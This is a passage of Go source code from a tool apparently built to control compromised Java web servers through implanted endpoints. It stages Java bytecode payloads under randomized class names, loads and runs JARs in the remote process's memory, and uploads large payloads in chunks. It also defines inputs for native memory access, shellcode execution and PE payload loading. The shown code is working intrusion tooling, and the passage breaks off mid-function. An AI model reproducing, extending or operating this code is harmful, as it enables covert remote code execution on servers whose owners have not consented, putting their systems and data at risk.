package app

import (
	"archive/zip"
	"bytes"
	"context"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"maps"
	"strconv"
	"strings"
	"time"

	"noone/internal/assets"
	"noone/internal/comm/envelope"
	"noone/internal/comm/ntlv"
	"noone/internal/comm/session"
	"noone/internal/fsmanager"
	"noone/internal/javaclass"
	"noone/internal/javaexec"
	"noone/internal/store"
)

// ==================== Input & Output DTOs ====================

type JavaJARLoadInput struct {
	Action      string               `json:"action,omitempty"` // load_disk | load_memory | assemble_begin | assemble_append | assemble_commit | assemble_abort
	Path        string               `json:"path,omitempty"`
	JarBytesB64 string               `json:"jar_bytes_b64,omitempty"`
	ArtifactID  string               `json:"artifact_id,omitempty"`
	Label       string               `json:"label,omitempty"`
	Parent      *javaexec.ParentSpec `json:"parent,omitempty"`
	UploadID    string               `json:"upload_id,omitempty"`
	TotalBytes  int                  `json:"total_bytes,omitempty"`
	SHA256      string               `json:"sha256,omitempty"`
	ChunkB64    string               `json:"chunk_b64,omitempty"`
	TimeoutMS   uint32               `json:"timeout_ms,omitempty"`
}

type JavaJARInspectInput struct {
	Action           string `json:"action,omitempty"` // list_jars | list_classes | describe
	JarID            string `json:"jar_id,omitempty"`
	Offset           int    `json:"offset,omitempty"`
	Limit            int    `json:"limit,omitempty"`
	Query            string `json:"query,omitempty"`
	IncludeResources bool   `json:"include_resources,omitempty"`
	ClassName        string `json:"class_name,omitempty"`
	ResourceName     string `json:"resource_name,omitempty"`
}

type JavaJARInvokeInput struct {
	Action     string   `json:"action,omitempty"` // invoke | run_main
	JarID      string   `json:"jar_id"`
	ClassName  string   `json:"class_name,omitempty"`
	Method     string   `json:"method,omitempty"`
	Args       string   `json:"args,omitempty"`
	InvokeArgs []string `json:"invoke_args,omitempty"`
	TimeoutMS  uint32   `json:"timeout_ms,omitempty"`
}

type JavaJARUnloadInput struct {
	JarID string `json:"jar_id"`
	Force bool   `json:"force,omitempty"`
}

type JavaJNARuntimeInput struct {
	Action      string         `json:"action,omitempty"` // status | install | uninstall | bridge_has | bridge_describe | bridge_acquire | bridge_invoke | bridge_release | bridge_status
	StagingPath string         `json:"staging_path,omitempty"`
	Force       bool           `json:"force,omitempty"`
	ToolID      string         `json:"tool_id,omitempty"`
	ConsumerID  string         `json:"consumer_id,omitempty"`
	LeaseID     string         `json:"lease_id,omitempty"`
	ToolAction  string         `json:"tool_action,omitempty"`
	CallArgs    map[string]any `json:"call_args,omitempty"`
}

type JavaJNAArgSpec struct {
	Type  string `json:"type"`
	Value any    `json:"value"`
}

type JavaJNANativeInput struct {
	Action           string           `json:"action"` // load_library | get_function | invoke | alloc | alloc_string | read_memory | write_memory | read_string | write_string | free | release_library | list_handles
	Library          string           `json:"library,omitempty"`
	LibID            string           `json:"lib_id,omitempty"`
	Symbol           string           `json:"symbol,omitempty"`
	CallFlags        int              `json:"call_flags,omitempty"`
	FnID             string           `json:"fn_id,omitempty"`
	ReturnType       string           `json:"return_type,omitempty"`
	ReturnLength     int              `json:"return_length,omitempty"`
	NativeArgs       []JavaJNAArgSpec `json:"args,omitempty"`
	CaptureLastError bool             `json:"capture_last_error,omitempty"`
	Size             int64            `json:"size,omitempty"`
	Wide             bool             `json:"wide,omitempty"`
	Value            string           `json:"value,omitempty"`
	HandleID         string           `json:"handle_id,omitempty"`
	MemID            string           `json:"mem_id,omitempty"`
	StrID            string           `json:"str_id,omitempty"`
	Address          string           `json:"address,omitempty"`
	Offset           int64            `json:"offset,omitempty"`
	Length           int              `json:"length,omitempty"`
	DataB64          string           `json:"data_b64,omitempty"`
	Hex              string           `json:"hex,omitempty"`
}

type JavaNativeProbeInput struct {
	StagingPath  string `json:"staging_path,omitempty"`
	VerifyHelper bool   `json:"verify_helper,omitempty"`
}

type JavaNativeShellcodeInput struct {
	PayloadB64       string `json:"payload_b64,omitempty"`
	PayloadHex       string `json:"payload_hex,omitempty"`
	PayloadPath      string `json:"payload_path,omitempty"`
	DeclaredOS       string `json:"declared_os"`
	DeclaredArch     string `json:"declared_arch"`
	DeclaredBits     string `json:"declared_bits"`
	EntryOffset      int    `json:"entry_offset,omitempty"`
	ArgText          string `json:"arg_text,omitempty"`
	ExecutionMode    string `json:"execution_mode,omitempty"` // helper | in_process
	ConfirmInProcess bool   `json:"confirm_in_process,omitempty"`
	StagingPath      string `json:"staging_path,omitempty"`
	TimeoutMS        uint32 `json:"timeout_ms,omitempty"`
}

type JavaNativePEInput struct {
	PayloadB64  string `json:"payload_b64,omitempty"`
	PayloadHex  string `json:"payload_hex,omitempty"`
	PayloadPath string `json:"payload_path,omitempty"`
	ExportName  string `json:"export_name,omitempty"`
	StagingPath string `json:"staging_path,omitempty"`
	TimeoutMS   uint32 `json:"timeout_ms,omitempty"`
}

// ==================== Host & Layer Staging Helpers ====================

func (s *Service) resolveCodeExecLayerPayload(site *store.Site, keys envelope.DerivedKeys, layerID string) ([]byte, error) {
	kh := hex.EncodeToString(keys.Magic[:])
	s.mu.Lock()
	if cur := s.pluginClients[site.ID]; cur != nil && cur.keyHash == kh && cur.ep == site.Endpoint {
		if cached, ok := cur.javaPayloads[layerID]; ok && cached.variantID == "java5-universal" && len(cached.payload) > 0 {
			out := append([]byte(nil), cached.payload...)
			s.mu.Unlock()
			return out, nil
		}
	}
	s.mu.Unlock()

	raw, err := assets.ResolveCodeExecLayer(layerID)
	if err != nil {
		return nil, err
	}
	renamed, _, err := javaclass.RandomizeClassName(raw, "Plugin")
	if err != nil {
		return nil, fmt.Errorf("randomize code exec layer %s: %w", layerID, err)
	}
	s.mu.Lock()
	cur := s.ensureCachedPluginClientLocked(site, kh)
	cur.javaPayloads[layerID] = cachedPluginPayload{
		variantID: "java5-universal",
		payload:   append([]byte(nil), renamed...),
	}
	s.mu.Unlock()
	return renamed, nil
}

func (s *Service) ensureCachedPluginClientLocked(site *store.Site, kh string) *cachedPluginClient {
	cur := s.pluginClients[site.ID]
	if cur == nil || cur.keyHash != kh || cur.ep != site.Endpoint {
		cur = &cachedPluginClient{
			keyHash:           kh,
			ep:                site.Endpoint,
			javaPayloads:      make(map[string]cachedPluginPayload),
			stagedHostLayers:  make(map[string]string),
			loadedJarBytes:    make(map[string][]byte),
			loadedJarSHA:      make(map[string]string),
			pendingJarUploads: make(map[string][]byte),
		}
		s.pluginClients[site.ID] = cur
	}
	if cur.javaPayloads == nil {
		cur.javaPayloads = make(map[string]cachedPluginPayload)
	}
	if cur.stagedHostLayers == nil {
		cur.stagedHostLayers = make(map[string]string)
	}
	if cur.loadedJarBytes == nil {
		cur.loadedJarBytes = make(map[string][]byte)
	}
	if cur.loadedJarSHA == nil {
		cur.loadedJarSHA = make(map[string]string)
	}
	if cur.pendingJarUploads == nil {
		cur.pendingJarUploads = make(map[string][]byte)
	}
	return cur
}

func (s *Service) invokeJavaExecHost(
	ctx context.Context,
	site *store.Site,
	keys envelope.DerivedKeys,
	pc session.EndpointSession,
	args map[string]any,
	timeoutMS uint32,
) (*session.PluginExecResponse, error) {
	hostPayload, err := s.resolveCodeExecLayerPayload(site, keys, assets.PluginIDJavaCodeExecHost)
	if err != nil {
		return nil, err
	}
	if timeoutMS == 0 {
		timeoutMS = javaexec.DefaultBytecodeTimeoutMS
	}
	resp, err := pc.InvokePlugin(ctx, session.PluginExecRequest{
		PluginID:  assets.PluginIDJavaCodeExecHost,
		PluginVer: "1.0.0",
		Payload:   hostPayload,
		Args:      args,
		TimeoutMS: timeoutMS,
	})
	if err != nil {
		return nil, err
	}
	if hid := strings.TrimSpace(ntlv.ScalarString(resp.Data["host_id"])); hid != "" {
		kh := hex.EncodeToString(keys.Magic[:])
		s.mu.Lock()
		cur := s.ensureCachedPluginClientLocked(site, kh)
		if cur.codeExecHostID != "" && cur.codeExecHostID != hid {
			clear(cur.stagedHostLayers)
			clear(cur.loadedJarBytes)
			clear(cur.loadedJarSHA)
			clear(cur.pendingJarUploads)
		}
		cur.codeExecHostID = hid
		s.mu.Unlock()
	}
	return resp, nil
}

func (s *Service) invokeJavaExecHostLayer(
	ctx context.Context,
	site *store.Site,
	keys envelope.DerivedKeys,
	pc session.EndpointSession,
	layerID, layerVer string,
	layerArgs map[string]any,
	timeoutMS uint32,
) (*session.PluginExecResponse, error) {
	var layerPayload []byte
	var err error
	if layerID == assets.PluginIDBytecodeLoader {
		layerPayload, _, _, _, err = s.resolveBuiltinPluginArtifact(ctx, site, keys, pc, assets.PluginIDBytecodeLoader)
	} else {
		layerPayload, err = s.resolveCodeExecLayerPayload(site, keys, layerID)
	}
	if err != nil {
		return nil, err
	}
	layerSHA := javaexec.SHA256Hex(layerPayload)
	layerSHABytes, _ := hex.DecodeString(layerSHA)

	kh := hex.EncodeToString(keys.Magic[:])
	s.mu.Lock()
	var alreadyStaged bool
	if cur := s.pluginClients[site.ID]; cur != nil && cur.keyHash == kh && cur.ep == site.Endpoint && cur.codeExecHostID != "" {
		alreadyStaged = cur.stagedHostLayers[layerID] == layerSHA
	}
	s.mu.Unlock()

	callArgs := map[string]any{
		"action":     []byte("layer_exec"),
		"layer_id":   []byte(layerID),
		"layer_ver":  []byte(layerVer),
		"layer_args": layerArgs,
	}
	if !alreadyStaged {
		callArgs["layer_payload"] = layerPayload
		callArgs["layer_sha256"] = layerSHABytes
	}
	resp, err := s.invokeJavaExecHost(ctx, site, keys, pc, callArgs, timeoutMS)
	if err != nil {
		return nil, err
	}
	if ntlv.ScalarString(resp.Data["error_code"]) == "layer_not_staged" && alreadyStaged {
		callArgs["layer_payload"] = layerPayload
		callArgs["layer_sha256"] = layerSHABytes
		resp, err = s.invokeJavaExecHost(ctx, site, keys, pc, callArgs, timeoutMS)
		if err != nil {
			return nil, err
		}
	}
	if resp.OK && ntlv.ScalarString(resp.Data["error_code"]) != "layer_not_staged" {
		s.mu.Lock()
		cur := s.ensureCachedPluginClientLocked(site, kh)
		cur.stagedHostLayers[layerID] = layerSHA
		s.mu.Unlock()
	}
	return resp, nil
}

func (s *Service) notifyJavaExecConsumerUnloaded(ctx context.Context, site *store.Site, keys envelope.DerivedKeys, pc session.EndpointSession, consumerID string) {
	if site == nil || consumerID == "" || consumerID == "*" {
		return
	}
	_, _ = s.invokeJavaExecHost(ctx, site, keys, pc, map[string]any{
		"action":     []byte("tools_bridge"),
		"sub_action": []byte("consumer_unloaded"),
		"sub_args": map[string]any{
			"consumer_id": []byte(consumerID),
		},
	}, 5000)
}

func (s *Service) uploadChunkedToHost(
	ctx context.Context,
	site *store.Site,
	keys envelope.DerivedKeys,
	pc session.EndpointSession,
	purpose string,
	data []byte,
	timeoutMS uint32,
) (string, error) {
	sha := javaexec.SHA256Hex(data)
	beginResp, err := s.invokeJavaExecHost(ctx, site, keys, pc, map[string]any{
		"action":      []byte("assemble_begin"),
		"purpose":     []byte(purpose),
		"total_bytes": []byte(strconv.Itoa(len(data))),
		"sha256":      []byte(sha),
	}, max(timeoutMS, 15000))
	if err != nil {
		return "", err
	}
	bm := ntlvStringMap(beginResp.Data)
	if !beginResp.OK || bm["ok"] == "0" {
		return "", &javaexec.Error{Code: firstNonEmpty(bm["error_code"], "upload_failed"), Message: firstNonEmpty(bm["error_message"], "assemble_begin failed")}
	}
	uploadID := bm["upload_id"]
	if uploadID == "" {
		return "", &javaexec.Error{Code: "upload_failed", Message: "missing upload_id from host assemble_begin"}
	}
	for off := 0; off < len(data); off += javaexec.JARChunkBytes {
		end := min(off+javaexec.JARChunkBytes, len(data))
		chunkResp, cerr := s.invokeJavaExecHost(ctx, site, keys, pc, map[string]any{
			"action":    []byte("assemble_append"),
			"upload_id": []byte(uploadID),
			"chunk":     data[off:end],
		}, max(timeoutMS, 15000))
		if cerr != nil {
			s.abortHostUpload(ctx, site, keys, pc, uploadID)
			return "", cerr
		}
		cm := ntlvStringMap(chunkResp.Data)
		if !chunkResp.OK || cm["ok"] == "0" {
			s.abortHostUpload(ctx, site, keys, pc, uploadID)
			return "", &javaexec.Error{Code: firstNonEmpty(cm["error_code"], "upload_failed"), Message: firstNonEmpty(cm["error_message"], "assemble_append failed")}
		}
	}
	return uploadID, nil
}

func (s *Service) abortHostUpload(ctx context.Context, site *store.Site, keys envelope.DerivedKeys, pc session.EndpointSession, uploadID string) {
	if uploadID == "" {
		return
	}
	_, _ = s.invokeJavaExecHost(ctx, site, keys, pc, map[string]any{
		"action":    []byte("assemble_abort"),
		"upload_id": []byte(uploadID),
	}, 5000)
}

func (s *Service) buildInMemoryJARFromArtifact(siteID, artifactID string) ([]byte, string, error) {
	art, ok := s.lookupJavaExecArtifact(siteID, artifactID)
	if !ok {
		return nil, "", &javaexec.Error{Code: "not_found", Message: "compiled artifact not found or expired: " + artifactID}
	}
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	manifest := "Manifest-Version: 1.0\r\nCreated-By: NoOne ECJ Snippet Compiler\r\n"
	if art.PrimaryClassName != "" {
		manifest += "Main-Class: " + art.PrimaryClassName + "\r\n"
	}
	mw, err := zw.Create("META-INF/MANIFEST.MF")
	if err != nil {
		return nil, "", err
	}
	if _, err := mw.Write([]byte(manifest)); err != nil {
		return nil, "", err
	}
	for _, cls := range art.Classes {
		raw, err := base64.StdEncoding.DecodeString(cls.ClassBytesB64)
		if err != nil {
			return nil, "", err
		}
		entry := strings.ReplaceAll(cls.ClassName, ".", "/") + ".class"
		cw, err := zw.Create(entry)
		if err != nil {
			return nil, "", err
		}
		if _, err := cw.Write(raw); err != nil {
			return nil, "", err
		}
	}
	if err := zw.Close(); err != nil {
		return nil, "", err
	}
	label := art.PrimaryClassName
	if idx := strings.LastIndexByte(label, '.'); idx >= 0 {
		label = label[idx+1:]
	}
	if label == "" {
		label = "snippet"
	}
	return buf.Bytes(), label + ".jar", nil
}

func (s *Service) lookupLoadedJarBytes(siteID, jarID string) ([]byte, string) {
	s.mu.Lock()
	defer s.mu.Unlock()
	if cur := s.pluginClients[siteID]; cur != nil {
		if b := cur.loadedJarBytes[jarID]; len(b) > 0 {
			return append([]byte(nil), b...), cur.loadedJarSHA[jarID]
		}
	}
	return nil, ""
}

func (s *Service) lookupLoadedJarSHA(siteID, jarID string) string {
	s.mu.Lock()
	defer s.mu.Unlock()
	if cur := s.pluginClients[siteID]; cur != nil {
		return cur.loadedJarSHA[jarID]
	}
	return ""
}

func (s *Service) rememberLoadedJarSHA(site *store.Site, keys envelope.DerivedKeys, jarID, sha string) {
	if jarID == "" || sha == "" {
		return
	}
	kh := hex.EncodeToString(keys.Magic[:])
	s.mu.Lock()
	cur := s.ensureCachedPluginClientLocked(site, kh)
	cur.loadedJarSHA[jarID] = strings.ToLower(strings.TrimSpace(sha))
	s.mu.Unlock()
}

func (s *Service) rememberLoadedJarBytes(site *store.Site, keys envelope.DerivedKeys, jarID string, raw []byte, sha string) {
	if jarID == "" || len(raw) == 0 || len(raw) > javaexec.MaxJARMemoryBytes {
		return
	}
	kh := hex.EncodeToString(keys.Magic[:])
	s.mu.Lock()
	cur := s.ensureCachedPluginClientLocked(site, kh)
	cur.loadedJarBytes[jarID] = append([]byte(nil), raw...)
	if sha == "" {
		sha = javaexec.SHA256Hex(raw)
	}
	cur.loadedJarSHA[jarID] = strings.ToLower(strings.TrimSpace(sha))
	s.mu.Unlock()
}

func (s *Service) forgetLoadedJarBytes(siteID, jarID string) {
	s.mu.Lock()
	if cur := s.pluginClients[siteID]; cur != nil {
		delete(cur.loadedJarBytes, jarID)
		delete(cur.loadedJarSHA, jarID)
	}
	s.mu.Unlock()
}

func (s *Service) fetchOrLookupLoadedJarForCompile(
	ctx context.Context,
	site *store.Site,
	keys envelope.DerivedKeys,
	pc session.EndpointSession,
	jarID string,
) ([]byte, string, error) {
	trimmed := strings.TrimSpace(jarID)
	if trimmed == "" {
		return nil, "", nil
	}
	if raw, sha := s.lookupLoadedJarBytes(site.ID, trimmed); len(raw) > 0 {
		return raw, sha, nil
	}
	var assembled bytes.Buffer
	offset := 0
	var sha string
	for {
		resp, err := s.invokeJavaExecHostLayer(ctx, site, keys, pc, javaexec.JARHostLayerID, javaexec.JARPluginVer, map[string]any{
			"action":    []byte("export_classpath_jar"),
			"jar_id":    []byte(trimmed),
			"offset":    []byte(strconv.Itoa(offset)),
			"max_bytes": []byte(strconv.Itoa(javaexec.JARChunkBytes)),
		}, 20000)
		if err != nil {
			return nil, "", err
		}
		m := ntlvStringMap(resp.Data)
		if !resp.OK || m["ok"] == "0" {
			return nil, "", &javaexec.Error{
				Code:    firstNonEmpty(resp.ErrorCode, m["error_code"], "handle_not_found"),
				Message: firstNonEmpty(resp.ErrorMessage, m["error_message"], "failed to export JAR classpath"),
			}
		}
		if sVal := strings.TrimSpace(m["sha256"]); sVal != "" {
			sha = strings.ToLower(sVal)
		}
		chunk, _ := resp.Data["chunk"].([]byte)
		if len(chunk) > 0 {
			if assembled.Len()+len(chunk) > javaexec.MaxJARMemoryBytes {
				return nil, "", &javaexec.Error{Code: "payload_too_large", Message: "exported JAR exceeds 16 MiB local ECJ classpath limit"}
			}
			assembled.Write(chunk)
			offset += len(chunk)
		}
		if m["eof"] == "1" || len(chunk) == 0 {
			break
		}
	}
	out := assembled.Bytes()
	if len(out) > 0 {
		s.rememberLoadedJarBytes(site, keys, trimmed, out, sha)
	}
	return out, sha, nil
}

func (s *Service) resolveLoadedJarForCompile(ctx context.Context, siteID, jarID string) ([]byte, string, error) {
	trimmed := strings.TrimSpace(jarID)
	if trimmed == "" {
		return nil, "", nil
	}
	if raw, sha := s.lookupLoadedJarBytes(siteID, trimmed); len(raw) > 0 {
		return raw, sha, nil
	}
	call, err := s.newRemotePluginClient(ctx, siteID, s.fileTimeout)
	if err != nil {
		return nil, "", err
	}
	defer call.cancel()
	if !strings.EqualFold(call.site.Runtime, "java") {
		return nil, "", &javaexec.Error{Code: "unsupported_runtime", Message: fmt.Sprintf("java.jar is only available for java sites (got %q)", call.site.Runtime)}
	}
	return s.fetchOrLookupLoadedJarForCompile(call.ctx, call.site, call.keys, call.sess, trimmed)
}

func (s *Service) probeTargetPlatformForCodeExec(ctx context.Context, site *store.Site, keys envelope.DerivedKeys, pc session.EndpointSession, stagingPath string, allowedRoots []string) (map[string]string, error) {
	args := map[string]any{"action": []byte("probe")}
	if strings.TrimSpace(stagingPath) != "" {
		args["staging_path"] = []byte(strings.TrimSpace(stagingPath))
	}
	if len(allowedRoots) > 0 {
		args["allowed_roots"] = []byte(strings.Join(allowedRoots, "\n"))
	}
	resp, err := s.invokeJavaExecHost(ctx, site, keys, pc, args, 10000)
	if err != nil {
		return nil, err
	}
	m := ntlvStringMap(resp.Data)
	if len(allowedRoots) > 0 {
		effectiveStaging := strings.TrimSpace(stagingPath)
		if effectiveStaging == "" {
			effectiveStaging = strings.TrimSpace(m["staging_dir"])
		}
		if effectiveStaging == "" {
			return nil, &fsmanager.Error{Code: "path_not_allowed", Message: "path outside allowed_roots: no writable staging directory within allowed_roots"}
		}
		if err := fsmanager.CheckAllowedRoots(effectiveStaging, allowedRoots); err != nil {
			return nil, err
		}
	}
	return m, nil
}

// ==================== Phase 2: java.jar Service Methods ====================

func (s *Service) LoadJavaJAR(ctx context.Context, actor Actor, siteID string, in JavaJARLoadInput) (*JavaExecEnvelope, error) {
	action := strings.ToLower(strings.TrimSpace(in.Action))
	if action == "" {
		switch {
		case strings.TrimSpace(in.Path) != "":
			action = "load_disk"
		case strings.TrimSpace(in.UploadID) != "" && strings.TrimSpace(in.ChunkB64) != "":
			action = "assemble_append"
		default:
			action = "load_memory"
		}
	}
	source := "java_exec"
	actName := "java.code_exec.jar_load"
	if actor.Type == "mcp" {
		source = "load_java_jar"
		actName = "mcp.load_java_jar"
	}
	authScope := s.buildActivityAuthScope(ctx, actor, siteID, ScopeCodeExecManage, nil)
	trace := newPluginRunTrace()
	timeoutMS := in.TimeoutMS
	if timeoutMS == 0 {
		timeoutMS = 30000
	}
	if timeoutMS > javaexec.MaxExecTimeoutMS {
		timeoutMS = javaexec.MaxExecTimeoutMS
	}

	call, err := s.newRemotePluginClient(ctx, siteID, max(s.fileTimeout, time.Duration(timeoutMS)*time.Millisecond+10*time.Second))
	if err != nil {
		s.logActivityWithDetails(ctx, actor, actName, siteID, in.Path, "deny", errorCodeOf(err), &store.ActivityDetails{Summary: "JAR load denied", Params: map[string]any{"action": action, "path": in.Path}, AuthScope: authScope, Result: errorResultDetails(err), HighRisk: true})
		return nil, err
	}
	defer call.cancel()
	reqCtx, site, keys, pc := call.ctx, call.site, call.keys, call.sess
	if !strings.EqualFold(site.Runtime, "java") {
		uErr := &javaexec.Error{Code: "unsupported_runtime", Message: fmt.Sprintf("java.jar is only available for java sites (got %q)", site.Runtime)}
		s.logActivityWithDetails(ctx, actor, actName, site.ID, in.Path, "deny", uErr.Code, &store.ActivityDetails{Summary: "JAR load rejected for non-Java site", Params: map[string]any{"action": action}, AuthScope: authScope, Result: errorResultDetails(uErr), HighRisk: true})
		return nil, uErr
	}

	if action == "assemble_begin" || action == "assemble_append" || action == "assemble_abort" {
		var uploadChunk []byte
		hostArgs := map[string]any{"action": []byte(action)}
		switch action {
		case "assemble_begin":
			hostArgs["purpose"] = []byte("jar")
			hostArgs["total_bytes"] = []byte(strconv.Itoa(in.TotalBytes))
			if in.SHA256 != "" {
				hostArgs["sha256"] = []byte(in.SHA256)
			}
		case "assemble_append":
			chunk, _, derr := javaexec.DecodeClassBytes(in.ChunkB64, "", javaexec.MaxJARMemoryBytes)
			if derr != nil {
				return nil, derr
			}
			uploadChunk = chunk
			hostArgs["upload_id"] = []byte(strings.TrimSpace(in.UploadID))
			hostArgs["chunk"] = chunk
		default:
			hostArgs["upload_id"] = []byte(strings.TrimSpace(in.UploadID))
		}
		resp, err := s.invokeJavaExecHost(reqCtx, site, keys, pc, hostArgs, timeoutMS)
		if err != nil {
			return nil, err
		}
		m := ntlvStringMap(resp.Data)
		status := "ok"
		errCode, errMsg := "", ""
		if !resp.OK || m["ok"] == "0" {
			status = "error"
			errCode = firstNonEmpty(resp.ErrorCode, m["error_code"], "upload_failed")
			errMsg = firstNonEmpty(resp.ErrorMessage, m["error_message"])
		}
		switch action {
		case "assemble_begin":
			if status == "ok" {
				uid := strings.TrimSpace(m["upload_id"])
				if uid == "" {
					uid = strings.TrimSpace(in.UploadID)
				}
				if uid != "" {
					kh := hex.EncodeToString(keys.Magic[:])
					s.mu.Lock()
					cur := s.ensureCachedPluginClientLocked(site, kh)
					cur.pendingJarUploads[uid] = nil
					s.mu.Unlock()
				}
			}
		case "assemble_append":
			uid := strings.TrimSpace(in.UploadID)
			if uid != "" {
				kh := hex.EncodeToString(keys.Magic[:])
				s.mu.Lock()
				cur := s.ensureCachedPluginClientLocked(site, kh)
				if status == "ok" {
					cur.pendingJarUploads[uid] = append(cur.pendingJarUploads[uid], uploadChunk...)
				} else {
					delete(cur.pendingJarUploads, uid)
				}
				s.mu.Unlock()
			}
		case "assemble_abort":
			uid := strings.TrimSpace(in.UploadID)
			if uid != "" {
				kh := hex.EncodeToString(keys.Magic[:])
				s.mu.Lock()
				cur := s.ensureCachedPluginClientLocked(site, kh)
				delete(cur.pendingJarUploads, uid)
				s.mu.Unlock()
			}
		}
		env := &JavaExecEnvelope{
			Panel:         javaexec.PanelJAR,
			Action:        action,
			Source:        source,
			PluginID:      javaexec.JARPluginID,
			LayerID:       javaexec.HostPluginID,
			PluginVer:     javaexec.JARPluginVer,
			RunID:         trace.runID,
			HostID:        m["host_id"],
			Status:        status,
			TargetSummary: firstNonEmpty(m["upload_id"], in.UploadID, action),
			CacheHit:      resp.CacheHit,
			DurationMS:    resp.DurationMS,
			ErrorCode:     errCode,
			ErrorMessage:  errMsg,
			Data:          resp.Data,
			Logs:          trace.logs(),
		}
		// Issue #20: intermediate assemble_append chunks do NOT spam site_java_exec_history.
		if action != "assemble_append" || status == "error" {
			s.persistJavaExecHistory(site.ID, env, map[string]any{"action": action, "upload_id": in.UploadID, "total_bytes": in.TotalBytes})
		}
		return env, nil
	}

	parent, err := javaexec.NormalizeJARParentSpec(in.Parent)
	if err != nil {
		return nil, err
	}

	layerArgs := map[string]any{
		"parent_kind": []byte(parent.Kind),
	}
	if parent.JarID != "" {
		layerArgs["parent_jar_id"] = []byte(parent.JarID)
	}
	if strings.TrimSpace(in.Label) != "" {
		layerArgs["label"] = []byte(strings.TrimSpace(in.Label))
	}

	var memRaw []byte
	var autoChunkedUploadID string
	var reqSummary map[string]any
	var targetSummary string
	started := time.Now()

	switch action {
	case "load_disk":
		p := strings.TrimSpace(in.Path)
		if p == "" {
			return nil, &javaexec.Error{Code: "invalid_argument", Message: "path is required for load_disk"}
		}
		layerArgs["action"] = []byte("load_disk")
		layerArgs["path"] = []byte(p)
		targetSummary = p
		reqSummary = map[string]any{"action": "load_disk", "path": p, "parent": parent}
		trace.add("prepare", "info", "Loading JAR from target disk path", reqSummary)
	case "load_memory", "assemble_commit":
		layerArgs["action"] = []byte("load_memory")
		switch {
		case strings.TrimSpace(in.UploadID) != "":
			layerArgs["upload_id"] = []byte(strings.TrimSpace(in.UploadID))
			targetSummary = firstNonEmpty(in.Label, in.UploadID)
			reqSummary = map[string]any{"action": action, "upload_id": in.UploadID, "parent": parent}
		case strings.TrimSpace(in.ArtifactID) != "":
			raw, label, aerr := s.buildInMemoryJARFromArtifact(site.ID, strings.TrimSpace(in.ArtifactID))
			if aerr != nil {
				return nil, aerr
			}
			memRaw = raw
			if strings.TrimSpace(in.Label) == "" {
				layerArgs["label"] = []byte(label)
			}
			targetSummary = firstNonEmpty(in.Label, label)
			reqSummary = map[string]any{"action": "load_memory", "artifact_id": in.ArtifactID, "size_bytes": len(raw), "parent": parent}
		default:
			raw, _, derr := javaexec.DecodeClassBytes(in.JarBytesB64, "", javaexec.MaxJARMemoryBytes)
			if derr != nil {
				return nil, derr
			}
			memRaw = raw
			targetSummary = firstNonEmpty(in.Label, "memory.jar")
			reqSummary = map[string]any{"action": "load_memory", "size_bytes": len(raw), "parent": parent}
		}
		if len(memRaw) > 0 {
			if len(memRaw) > javaexec.MaxJARInlineBytes {
				uid, uerr := s.uploadChunkedToHost(reqCtx, site, keys, pc, "jar", memRaw, timeoutMS)
				if uerr != nil {
					return nil, uerr
				}
				autoChunkedUploadID = uid
				layerArgs["upload_id"] = []byte(uid)
				trace.add("artifact", "info", "Chunked memory JAR uploaded to host", map[string]any{"upload_id": uid, "size_bytes": len(memRaw)})
			} else {
				layerArgs["jar_bytes"] = memRaw
			}
		}
		trace.add("dispatch", "info", "Mounting in-memory JAR handle", reqSummary)
	default:
		return nil, &javaexec.Error{Code: "invalid_argument", Message: fmt.Sprintf("unsupported jar load action %q", action)}
	}

	resp, err := s.invokeJavaExecHostLayer(reqCtx, site, keys, pc, javaexec.JARHostLayerID, javaexec.JARPluginVer, layerArgs, timeoutMS)
	if err != nil {
		return nil, err
	}
	durMS := time.Since(started).Milliseconds()
	m := ntlvStringMap(resp.Data)
	var pendingUploadRaw []byte
	if (action == "load_memory" || action == "assemble_commit") && strings.TrimSpace(in.UploadID) != "" {
		uid := strings.TrimSpace(in.UploadID)
		kh := hex.EncodeToString(keys.Magic[:])
		s.mu.Lock()
		cur := s.ensureCachedPluginClientLocked(site, kh)
		if cur.pendingJarUploads != nil {
			pendingUploadRaw = cur.pendingJarUploads[uid]
			delete(cur.pendingJarUploads, uid)
		}
		s.mu.Unlock()
	}
	if autoChunkedUploadID != "" {
		if resp.Data == nil {
			resp.Data = make(map[string]any)
		}
		resp.Data["chunked_upload"] = true
		if _, ok := resp.Data["upload_id"]; !ok {
			resp.Data["upload_id"] = autoChunkedUploadID
		}
	}
	status := "ok"
	errCode, errMsg := "", ""
	if !resp.OK || m["ok"] == "0" {
		status = "error"
		errCode = firstNonEmpty(resp.ErrorCode, m["error_code"], "jar_load_failed")
		errMsg = firstNonEmpty(resp.ErrorMessage, m["error_message"])
		trace.add("response", "error", "JAR load failed", map[string]any{"error_code": errCode, "error_message": errMsg})
	} else {
		switch {
		case len(memRaw) > 0:
			s.rememberLoadedJarBytes(site, keys, m["jar_id"], memRaw, m["sha256"])
		case len(pendingUploadRaw) > 0:
			s.rememberLoadedJarBytes(site, keys, m["jar_id"], pendingUploadRaw, m["sha256"])
		case action == "load_disk" && m["sha256"] != "":
			s.rememberLoadedJarSHA(site, keys, m["jar_id"], m["sha256"])
		}
		targetSummary = firstNonEmpty(m["jar_id"], targetSummary)
		trace.add("response", "success", "JAR handle mounted on host", map[string]any{"jar_id": m["jar_id"], "class_count": m["class_count"], "multi_release": m["multi_release"]})
	}

	env := &JavaExecEnvelope{
		Panel:         javaexec.PanelJAR,
		Action:        action,
		Source:        source,
		PluginID:      javaexec.JARPluginID,
		LayerID:       javaexec.JARHostLayerID,
		PluginVer:     javaexec.JARPluginVer,
		RunID:         trace.runID,
		HostID:        m["host_id"],
		Status:        status,
		TargetSummary: targetSummary,
		CacheHit:      m["layer_cache_hit"] == "1",
		DurationMS:    durMS,
		ErrorCode:     errCode,
		ErrorMessage:  errMsg,
		Data:          resp.Data,
		Logs:          trace.logs(),
	}
	s.persistJavaExecHistory(site.ID, env, reqSummary)
	s.logActivityWithDetails(ctx, actor, actName, site.ID, targetSummary, "allow", firstNonEmpty(errCode, "ok"), &store.ActivityDetails{
		Summary:   "Loaded JAR " + targetSummary,
		Params:    reqSummary,
		AuthScope: authScope,
		Result:    map[string]any{"status": status, "jar_id": m["jar_id"], "error_code": errCode},
		HighRisk:  true,
	})
	return env, nil
}

func (s *Service) InspectJavaJAR(ctx context.Context, actor Actor, siteID string, in JavaJARInspectInput) (*JavaExecEnvelope, error) {
	action := strings.ToLower(strings.TrimSpace(in.Action))
	if action == "" {
		action = "list_jars"
	}
	layerArgs := map[string]any{"action": []byte(action)}
